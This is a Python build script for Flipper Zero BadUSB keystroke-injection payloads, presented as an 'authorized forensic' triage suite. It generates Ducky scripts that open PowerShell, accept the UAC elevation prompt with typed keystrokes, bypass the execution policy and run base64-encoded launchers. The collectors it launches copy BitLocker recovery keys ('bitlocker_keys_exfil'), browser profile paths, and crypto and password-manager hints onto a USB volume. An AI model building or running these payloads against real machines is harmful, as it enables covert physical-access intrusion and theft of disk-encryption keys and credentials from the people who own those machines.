#!/usr/bin/env python3
"""Build Flipper / Momentum BadUSB payloads from the reviewed PowerShell sources.

HID-only: the Flipper types keystrokes. Collection writes to the BadUSB_MSC
composite volume labeled BADUSBMSC (FAT16 image created by the FAP).
The FAP presents HID and mass storage together; these scripts do not use
MASS_STORAGE_MOUNT, MASS_STORAGE_UMOUNT, or ATTACKMODE.

EncodedCommand is UTF-16LE base64 of a short launcher (00-07 and
bitlocker_keys_exfil) or the display-only collector (bitlocker_keys_display).
The launcher waits for volume label BADUSBMSC and runs the matching
script from the payloads folder on that volume. Ducky / BadUSB text contains no
$ or % characters.

HID typing uses DELAY 50 between STRING chunks and DELAY 1000 before
ENTER so long base64 is less likely to be mistyped.
"""

from __future__ import annotations

import base64
import re
import shutil
from pathlib import Path

ROOT = Path(__file__).resolve().parent
SRC = ROOT / "src"
PAYLOADS_DIR = ROOT / "payloads"
ATTACKMODE_DIR = ROOT / "attackmode"
LAUNCHERS_DIR = SRC / "launchers"

COMMON_BEGIN = "# --- begin common ---\n"
COMMON_END = "# --- end common ---\n"

# Short launchers must stay well under the Windows console command-line limit
# (~8191). Target ~3000 so HID typing is short and reliable.
MAX_LAUNCHER_CMDLINE = 3000
MAX_EMBEDDED_CMDLINE = 8000
HID_CHUNK_DELAY_MS = 50
HID_ENTER_DELAY_MS = 1000

TITLES = {
    "00_forensic_triage_all.txt": "ONE-BUTTON forensic triage (all modules)",
    "01_bitlocker_keys.txt": "BitLocker status and protectors",
    "02_system_triage.txt": "System triage snapshot",
    "03_process_network.txt": "Process and network snapshot",
    "04_browser_paths.txt": "Browser profile path inventory (dir only)",
    "05_usb_pnp_history.txt": "USB and PnP registry history (reg query)",
    "06_crypto_hints.txt": "Crypto and password-manager hints",
    "07_time_skew.txt": "OS time, timezone, and w32tm skew",
    "bitlocker_keys_exfil.txt": "BitLocker key exfil (short launcher)",
}

PAYLOADS = [
    "00_forensic_triage_all.txt",
    "01_bitlocker_keys.txt",
    "02_system_triage.txt",
    "03_process_network.txt",
    "04_browser_paths.txt",
    "05_usb_pnp_history.txt",
    "06_crypto_hints.txt",
    "07_time_skew.txt",
]

RETIRED_DUCKY = [
    "08_msc_mount_test.txt",
    "08_msc_mount_test_relative.txt",
    "08_msc_mount_test_forensic_suite_path.txt",
    "bitlocker_keys_exfil_embedded.txt",
]

HOST_WRITE_RE = re.compile(
    r"""(?ix)
    Users\\Public
    | \\Desktop\\
    # Start-Transcript is allowed only when it targets the fail-closed evidence
    # root transcript ($global:__transcript); any other transcript is a host write.
    | Start-Transcript(?!\s+-Path\s+\$global:__transcript\b)
    | \$env:TEMP
    | \$env:TMP
    | Out-File\s+[^$]
    | Tee-Object
    | New-Item\s+.*C:\\Users
    | Set-Content\s+C:
    | Add-Content\s+C:
    | BLKeys_debug
    """
)

# Compact on purpose: the encoded command is HID-typed and must stay short.
# Looks up BADUSBMSC by label, then runs payloads\<name> (or \<name> at root).
LAUNCHER_TEMPLATE = r"""$ErrorActionPreference='SilentlyContinue'
$names=@(SCRIPT_NAMES)
$dest=$null
$letter=$null
Write-Host 'Waiting 150s for BADUSBMSC...'
for($i=0;$i -lt 150;$i++){
  try{
    $v=Get-Volume -FileSystemLabel 'BADUSBMSC' -EA SilentlyContinue | Select -First 1
    if($v -and $v.DriveLetter){$letter=([string]$v.DriveLetter).Trim().TrimEnd(':')+':'}
  }catch{$letter=$null}
  if(-not $letter){
    try{
      foreach($d in @(Get-CimInstance Win32_LogicalDisk)){
        if($d.DeviceID -and (($d.VolumeName+'').Trim() -eq 'BADUSBMSC')){$letter=$d.DeviceID;break}
      }
    }catch{}
  }
  if($letter){
    foreach($n in $names){
      foreach($p in @(($letter+'\payloads\'+$n),($letter+'\'+$n))){
        if(Test-Path $p){$dest=$p;break}
      }
      if($dest){break}
    }
    if($dest){break}
  }
  Start-Sleep 1
}
if(-not $dest){
  Write-Host 'FAIL: no BADUSBMSC payload. No host writes.'
  Start-Sleep 20
  exit 2
}
Set-ExecutionPolicy Bypass -Scope Process -Force
& $dest -EvidenceRoot ($letter+'\Evidence')
"""

PAYLOADS_README = """Copy this entire payloads folder to the root of the BADUSBMSC
volume presented by the BadUSB_MSC Flipper app.

ONE-TIME LAB STEP (required for 00-07 and bitlocker_keys_exfil):
1. Open Apps -> USB -> BadUSB MSC and wait for the Windows letter.
2. Copy this payloads folder to the volume root so you have
   BADUSBMSC:\\payloads\\00_forensic_triage_all.ps1 through
   07_time_skew.ps1 and bitlocker_keys_exfil.ps1.
3. Safely eject BADUSBMSC, then close the app so drive.img is saved.

After that, field runs can launch the matching .txt payload from
inside BadUSB MSC. If these scripts are missing, launchers fail
closed and write nothing on the host.

Copy by the Windows volume (long filenames). Do not rely on the
SD apps_data/badusb_msc/files/ 8.3 mirror for these names.

bitlocker_keys_display.txt does not write files; it only shows
keys on screen and does not need this folder.

The Flipper payloads are HID-only. They do not use MASS_STORAGE_MOUNT.
The virtual disk is already mounted by the BadUSB_MSC app.

The default FAP image is about 8 MiB FAT16. Keep collections small,
or ask for a larger drive.img / FAP rebuild if you need more room.

Authorized forensic use only.
"""

ATTACKMODE_README = """# ATTACKMODE variants retired

This suite is HID-only. The Flipper types an elevated PowerShell command.
Collection writes to the BadUSB_MSC composite volume labeled BADUSBMSC.

Hak5 ATTACKMODE STORAGE and Momentum MASS_STORAGE_MOUNT are not used.
Stock Flipper / Momentum BadUSB is switchable (HID or MSC, not both).
True Twin Duck HID plus mass storage comes from the BadUSB_MSC FAP,
which already presents the disk before these keyboard payloads run.

Use the payloads in the parent folder from inside the BadUSB_MSC app.
"""


def encode_command(ps1: str) -> str:
    # Windows PowerShell -EncodedCommand expects Unicode (UTF-16LE) with no BOM.
    script = ps1.replace("\n", "\r\n")
    if not script.endswith("\r\n"):
        script += "\r\n"
    return base64.b64encode(script.encode("utf-16le")).decode("ascii")


def chunk_b64(b64: str, width: int = 50) -> list[str]:
    return [b64[i : i + width] for i in range(0, len(b64), width)]


def append_encoded_command(lines: list[str], b64: str) -> None:
    lines.append("STRING powershell -NoP -EncodedCommand")
    lines.append(f"DELAY {HID_CHUNK_DELAY_MS}")
    chunks = chunk_b64(b64, 50)
    for i, chunk in enumerate(chunks):
        if i == 0:
            # Leading space on the first base64 chunk so a space separates EncodedCommand and the blob.
            lines.append("STRING  " + chunk)
        else:
            lines.append("STRING " + chunk)
        if i < len(chunks) - 1:
            lines.append(f"DELAY {HID_CHUNK_DELAY_MS}")


def elevation_header(lines: list[str], *, title: str, rem_extra: list[str]) -> None:
    lines.extend(
        [
            f"REM Forensic suite - {title}",
            *rem_extra,
            "REM English UAC uses ALT y. Run after RAM capture when possible.",
            "",
            # Matches the hand-tuned header already committed in the *.txt payloads:
            # wait for the BADUSBMSC volume to mount, dismiss any popup, open Run.
            "REM Wait for the BADUSBMSC volume to finish mounting BEFORE typing anything",
            "DELAY 45000",
            "ESCAPE",
            "DELAY 300",
            "ESCAPE",
            "DELAY 500",
            "GUI r",
            "DELAY 1000",
            "GUI r",
            "DELAY 1000",
            "STRING powershell -NoP",
            "DELAY 800",
            "CTRL-SHIFT ENTER",
            "DELAY 5000",
            "ALT y",
            "DELAY 5000",
            "BACKSPACE",
            "BACKSPACE",
            "BACKSPACE",
            "BACKSPACE",
            "BACKSPACE",
            "BACKSPACE",
            "DELAY 200",
        ]
    )


def hid_common_rems() -> list[str]:
    return [
        "REM Authorized forensic use only. HID-only Flipper BadUSB (keyboard).",
        "REM Writes ONLY to the BadUSB_MSC volume labeled BADUSBMSC.",
        "REM Fail closed: if no BADUSBMSC volume with payloads appears, nothing is written on the host.",
        "REM Launch the BadUSB_MSC app first so the volume is already mounted.",
        "REM One-time lab step: copy the payloads folder onto BADUSBMSC, eject, close the app.",
        "REM The Flipper only types. It does not issue a Flipper mass-storage mount command.",
    ]


def make_ducky(name: str, b64: str, *, title: str | None = None, rem_extra: list[str] | None = None) -> str:
    use_title = title or TITLES[name]
    extra = rem_extra if rem_extra is not None else hid_common_rems()
    lines: list[str] = []
    elevation_header(lines, title=use_title, rem_extra=extra)
    append_encoded_command(lines, b64)
    lines.extend(
        [
            f"DELAY {HID_ENTER_DELAY_MS}",
            "ENTER",
            "DELAY 2000",
            "",
        ]
    )
    return "\n".join(lines)


def validate_no_dollar_percent(name: str, text: str) -> None:
    for i, line in enumerate(text.splitlines(), 1):
        if "$" in line or "%" in line:
            raise SystemExit(f"{name}:{i} contains a dollar or percent sign: {line}")
        if line.startswith("STRING ") and "EncodedCommand" not in line and "powershell" not in line:
            payload = line[len("STRING ") :]
            if payload.startswith(" "):
                payload = payload[1:]
            if payload and not re.fullmatch(r"[A-Za-z0-9+/=]+", payload):
                raise SystemExit(f"{name}:{i} STRING chunk is not base64: {line}")


def assert_no_msc(name: str, text: str) -> None:
    for i, line in enumerate(text.splitlines(), 1):
        stripped = line.strip()
        if stripped.upper().startswith("REM"):
            continue
        upper = stripped.upper()
        for token in ("MASS_STORAGE_MOUNT", "MASS_STORAGE_UMOUNT", "ATTACKMODE"):
            if upper.startswith(token) or upper.startswith("STRING " + token):
                raise SystemExit(f"{name}:{i}: HID-only payload must not contain {token}")


def validate_ducky(name: str, text: str) -> None:
    validate_no_dollar_percent(name, text)
    assert_no_msc(name, text)
    if "CTRL-SHIFT ENTER" not in text or "ALT y" not in text:
        raise SystemExit(f"{name}: missing elevation keys")
    if "EncodedCommand" not in text:
        raise SystemExit(f"{name}: missing EncodedCommand")
    if "BACKSPACE" not in text:
        raise SystemExit(f"{name}: missing BACKSPACE after UAC")
    if f"DELAY {HID_CHUNK_DELAY_MS}" not in text:
        raise SystemExit(f"{name}: missing DELAY {HID_CHUNK_DELAY_MS} between STRING chunks")
    if f"DELAY {HID_ENTER_DELAY_MS}" not in text:
        raise SystemExit(f"{name}: missing DELAY {HID_ENTER_DELAY_MS} before ENTER")


def validate_ps(name: str, ps1: str) -> None:
    if HOST_WRITE_RE.search(ps1):
        raise SystemExit(f"{name}: possible host-disk write pattern found")
    for pat in (
        r"C:\\Users\\Public",
        r"C:\\Windows\\Temp",
        r"\\\\Temp\\\\",
        r"BLKeys_debug",
        r"Start-Transcript(?!\s+-Path\s+\$global:__transcript\b)",  # host-dir transcripts only; evidence-root transcript is allowed
    ):
        if re.search(pat, ps1, re.I):
            raise SystemExit(f"{name}: forbidden path/token {pat}")
    if "Get-EvidenceRoot" not in ps1 or "exit 2" not in ps1:
        raise SystemExit(f"{name}: missing fail-closed evidence mount logic")
    if "BADUSBMSC" not in ps1:
        raise SystemExit(f"{name}: collector must target volume label BADUSBMSC")


def decode_check(ps1: str, b64: str) -> None:
    raw = base64.b64decode(b64)
    text = raw.decode("utf-16le")
    a = ps1.replace("\r\n", "\n").replace("\r", "\n").strip()
    b = text.replace("\r\n", "\n").replace("\r", "\n").strip()
    if a != b:
        raise SystemExit("base64 round-trip mismatch")


def extract_b64_from_ducky(text: str) -> str:
    parts: list[str] = []
    started = False
    for line in text.splitlines():
        if line.startswith("STRING powershell -NoP -EncodedCommand"):
            started = True
            continue
        if not started:
            continue
        if line.startswith("STRING "):
            chunk = line[len("STRING ") :]
            if chunk.startswith(" "):
                chunk = chunk[1:]
            parts.append(chunk)
        elif line.startswith("DELAY") or line.startswith("ENTER") or line == "":
            if line.startswith("ENTER"):
                break
            continue
        else:
            if parts:
                break
    return "".join(parts)


def validate_no_host_writes(name: str, ps1: str) -> None:
    if HOST_WRITE_RE.search(ps1):
        raise SystemExit(f"{name}: possible host-disk write pattern found")
    for pat in (
        r"C:\\Users\\Public",
        r"C:\\Windows\\Temp",
        r"\\\\Temp\\\\",
        r"BLKeys_debug",
        r"Start-Transcript(?!\s+-Path\s+\$global:__transcript\b)",  # host-dir transcripts only; evidence-root transcript is allowed
        r"Out-File",
        r"Tee-Object",
        r"Set-Content",
        r"Add-Content",
    ):
        if re.search(pat, ps1, re.I):
            raise SystemExit(f"{name}: forbidden path/token {pat}")


def make_embedded_ducky(name: str, b64: str, *, title: str, rem_extra: list[str]) -> str:
    lines: list[str] = []
    extra = ["REM Authorized forensic use only. HID-only Flipper BadUSB (keyboard)."] + list(rem_extra)
    elevation_header(lines, title=title, rem_extra=extra)
    append_encoded_command(lines, b64)
    lines.append(f"DELAY {HID_ENTER_DELAY_MS}")
    lines.append("ENTER")
    lines.append("DELAY 2000")
    lines.append("")
    return "\n".join(lines)


def validate_embedded_ducky(name: str, text: str) -> None:
    validate_ducky(name, text)


def build_embedded(name: str, src_name: str, *, title: str, rem_extra: list[str], extra_ps_checks) -> None:
    src = SRC / src_name
    if not src.is_file():
        raise SystemExit(f"missing source {src}")
    ps1 = src.read_text()
    validate_no_host_writes(src_name, ps1)
    extra_ps_checks(src_name, ps1)
    b64 = encode_command(ps1)
    cmdline = "powershell -NoP -EncodedCommand " + b64
    if len(cmdline) > MAX_EMBEDDED_CMDLINE:
        raise SystemExit(f"{src_name} encoded command is too long for a console command line ({len(cmdline)})")
    decode_check(ps1, b64)
    ducky = make_embedded_ducky(name, b64, title=title, rem_extra=rem_extra)
    validate_embedded_ducky(name, ducky)
    extracted = extract_b64_from_ducky(ducky)
    if extracted != b64:
        raise SystemExit(f"{name}: EncodedCommand extract mismatch")
    decode_check(ps1, extracted)
    out = ROOT / name
    out.write_text(ducky, encoding="ascii")
    print(f"wrote {name}  bytes={out.stat().st_size}  b64={len(b64)}  cmdline={len(cmdline)}")


def check_exfil_ps(name: str, ps1: str) -> None:
    for token in ("BADUSBMSC", "exit 2", "Bitlocker_Key_Recovery", "BLKeys.txt", "DONE.txt", "manage-bde"):
        if token not in ps1:
            raise SystemExit(f"{name}: missing required token {token}")
    if "FileSystemLabel" not in ps1:
        raise SystemExit(f"{name}: should prefer Get-Volume -FileSystemLabel for BADUSBMSC")
    if "Win32_LogicalDisk" not in ps1:
        raise SystemExit(f"{name}: should also match Win32_LogicalDisk VolumeName")
    if "150" not in ps1:
        raise SystemExit(f"{name}: missing 150-second wait")
    if "WriteAllText" not in ps1:
        raise SystemExit(f"{name}: expected WriteAllText to the evidence volume only")
    if "param" not in ps1 or "EvidenceRoot" not in ps1:
        raise SystemExit(f"{name}: must accept -EvidenceRoot from the short launcher")


def check_display_ps(name: str, ps1: str) -> None:
    for token in ("manage-bde", "PHOTO THIS WINDOW", "Start-Sleep"):
        if token not in ps1:
            raise SystemExit(f"{name}: missing required token {token}")
    if "WriteAllText" in ps1 or "New-Item" in ps1:
        raise SystemExit(f"{name}: display payload must not write files")
    if "300" not in ps1:
        raise SystemExit(f"{name}: expected a 300-second display sleep")


def format_ps_names(names: list[str]) -> str:
    return ", ".join("'" + n.replace("'", "''") + "'" for n in names)


def write_launcher(script_names: list[str], out_name: str) -> str:
    text = LAUNCHER_TEMPLATE.replace("SCRIPT_NAMES", format_ps_names(script_names))
    if "SCRIPT_NAMES" in text:
        raise SystemExit("launcher template substitution failed")
    path = LAUNCHERS_DIR / out_name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return text


def validate_launcher_ps(name: str, launch_ps: str, script_names: list[str]) -> str:
    if "BADUSBMSC" not in launch_ps or "exit 2" not in launch_ps:
        raise SystemExit(f"{name} launcher missing fail-closed volume logic")
    if "FileSystemLabel" not in launch_ps or "Win32_LogicalDisk" not in launch_ps:
        raise SystemExit(f"{name} launcher must prefer FileSystemLabel then VolumeName")
    if "Users\\Public" in launch_ps or "Start-Transcript" in launch_ps:
        raise SystemExit(f"{name} launcher looks like it writes to the host")
    if "150" not in launch_ps:
        raise SystemExit(f"{name} launcher must wait 150 seconds for the volume")
    if "payloads" not in launch_ps:
        raise SystemExit(f"{name} launcher must run payloads\\\\ from BADUSBMSC")
    for script in script_names:
        if script not in launch_ps:
            raise SystemExit(f"{name} launcher must include {script}")
    decoded_len = len(launch_ps)
    if decoded_len > 1500:
        raise SystemExit(f"{name} decoded launcher is {decoded_len} chars; want under ~1500")
    b64 = encode_command(launch_ps)
    cmdline = "powershell -NoP -EncodedCommand " + b64
    if len(cmdline) > MAX_LAUNCHER_CMDLINE:
        raise SystemExit(
            f"{name} encoded launcher is too long for HID typing ({len(cmdline)} > {MAX_LAUNCHER_CMDLINE})"
        )
    decode_check(launch_ps, b64)
    return b64, cmdline


def write_short_ducky(
    ducky_name: str,
    launch_ps: str,
    b64: str,
    cmdline: str,
    *,
    title: str | None = None,
    rem_extra: list[str] | None = None,
) -> None:
    ducky = make_ducky(ducky_name, b64, title=title, rem_extra=rem_extra)
    validate_ducky(ducky_name, ducky)
    extracted = extract_b64_from_ducky(ducky)
    if extracted != b64:
        raise SystemExit(f"{ducky_name}: EncodedCommand extract mismatch")
    decode_check(launch_ps, extracted)
    out = ROOT / ducky_name
    out.write_text(ducky, encoding="ascii")
    print(
        f"wrote {ducky_name}  bytes={out.stat().st_size}  b64={len(b64)}  cmdline={len(cmdline)}  decoded={len(launch_ps)}"
    )


def sync_common_into_collectors() -> None:
    common_path = SRC / "common.ps1"
    if not common_path.is_file():
        raise SystemExit(f"missing {common_path}")
    common = common_path.read_text()
    if not common.endswith("\n"):
        common += "\n"
    block = COMMON_BEGIN + common + COMMON_END
    for ducky_name in PAYLOADS:
        ps_name = ducky_name.replace(".txt", ".ps1")
        path = SRC / ps_name
        text = path.read_text()
        if COMMON_BEGIN not in text or COMMON_END not in text:
            raise SystemExit(f"{ps_name}: missing common begin/end markers")
        start = text.index(COMMON_BEGIN)
        end = text.index(COMMON_END) + len(COMMON_END)
        new = text[:start] + block + text[end:]
        if new != text:
            path.write_text(new, encoding="utf-8")
            print(f"synced common into {ps_name}")
        else:
            print(f"common already current in {ps_name}")


def sync_payloads_folder() -> None:
    PAYLOADS_DIR.mkdir(parents=True, exist_ok=True)
    names = [ducky.replace(".txt", ".ps1") for ducky in PAYLOADS]
    names.append("bitlocker_keys_exfil.ps1")
    for ps_name in names:
        src = SRC / ps_name
        if not src.is_file():
            raise SystemExit(f"missing collector {src}")
        dest = PAYLOADS_DIR / ps_name
        shutil.copyfile(src, dest)
        print(f"copied payloads/{ps_name}")
    readme = PAYLOADS_DIR / "README.TXT"
    readme.write_text(PAYLOADS_README, encoding="ascii")
    print(f"wrote payloads/README.TXT  bytes={readme.stat().st_size}")


def retire_msc_artifacts() -> None:
    for name in RETIRED_DUCKY:
        path = ROOT / name
        if path.exists():
            path.unlink()
            print(f"removed {name}")
    ATTACKMODE_DIR.mkdir(parents=True, exist_ok=True)
    for path in sorted(ATTACKMODE_DIR.iterdir()):
        if path.is_file() and path.name != "README.md":
            path.unlink()
            print(f"removed attackmode/{path.name}")
    readme = ATTACKMODE_DIR / "README.md"
    readme.write_text(ATTACKMODE_README, encoding="ascii")
    print(f"wrote attackmode/README.md  bytes={readme.stat().st_size}")


def main() -> int:
    retire_msc_artifacts()
    sync_common_into_collectors()
    exfil_src = SRC / "bitlocker_keys_exfil.ps1"
    if not exfil_src.is_file():
        raise SystemExit(f"missing source {exfil_src}")
    exfil_ps = exfil_src.read_text()
    validate_no_host_writes("bitlocker_keys_exfil.ps1", exfil_ps)
    check_exfil_ps("bitlocker_keys_exfil.ps1", exfil_ps)
    sync_payloads_folder()

    for ducky_name in PAYLOADS:
        ps_name = ducky_name.replace(".txt", ".ps1")
        collector = SRC / ps_name
        if not collector.is_file():
            raise SystemExit(f"missing source {collector}")
        validate_ps(ps_name, collector.read_text())
        launch_ps = write_launcher([ps_name], ps_name)
        b64, cmdline = validate_launcher_ps(ps_name, launch_ps, [ps_name])
        write_short_ducky(ducky_name, launch_ps, b64, cmdline)

    exfil_names = ["bitlocker_keys_exfil.ps1", "01_bitlocker_keys.ps1"]
    launch_ps = write_launcher(exfil_names, "bitlocker_keys_exfil.ps1")
    b64, cmdline = validate_launcher_ps("bitlocker_keys_exfil.ps1", launch_ps, exfil_names)
    write_short_ducky(
        "bitlocker_keys_exfil.txt",
        launch_ps,
        b64,
        cmdline,
        title=TITLES["bitlocker_keys_exfil.txt"],
        rem_extra=[
            "REM Authorized forensic use only. HID-only Flipper BadUSB (keyboard).",
            "REM Writes ONLY to the BadUSB_MSC volume labeled BADUSBMSC.",
            "REM Fail closed: if no BADUSBMSC volume with payloads appears, nothing is written on the host.",
            "REM Runs payloads\\bitlocker_keys_exfil.ps1, or payloads\\01_bitlocker_keys.ps1 if that is missing.",
            "REM One-time lab step: copy the payloads folder onto BADUSBMSC, eject, close the app.",
            "REM Launch the BadUSB_MSC app first so the volume is already mounted.",
            "REM The Flipper only types. It does not issue a Flipper mass-storage mount command.",
        ],
    )

    build_embedded(
        "bitlocker_keys_display.txt",
        "bitlocker_keys_display.ps1",
        title="Display BitLocker keys for photographic documentation",
        rem_extra=[
            "REM Shows manage-bde status and protectors in an elevated PowerShell window.",
            "REM No mass storage and no file writes. Photograph the window; it stays open 5 minutes.",
        ],
        extra_ps_checks=check_display_ps,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
